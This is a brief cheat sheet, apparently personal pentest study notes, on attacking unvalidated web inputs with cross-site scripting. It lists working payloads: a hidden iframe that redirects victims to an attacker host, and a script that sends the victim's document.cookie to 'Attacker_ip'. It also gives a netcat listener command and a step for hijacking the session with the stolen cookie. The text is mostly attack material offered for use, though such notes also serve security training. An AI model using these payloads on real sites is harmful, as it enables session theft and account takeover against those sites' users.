## Goals
* To attack on non-validated user input.

## Check XSS
To enter scripts into user inputs
* Local XSS: `<script>Hi</script>`
* Browser redirection: `<iframe SRC="http://Attacker_IP/report" height = "0" width ="0"></iframe>`

To listen to remote connection from browser redirection
* In attacker machine, `nc -nlvp 80`

## Steal cookies
No need to have a bogus.php page
* `nc -nlvp 80`
* `<script>new Image().src="http://Attacker_ip/bogus.php?output="+document.cookie;</script>`
* Use Cookies Manager+ to open victim website with stolen cookie.
![image](https://user-images.githubusercontent.com/55306768/70600573-9acfd900-1c22-11ea-8bcc-2ffd67f9290a.png)
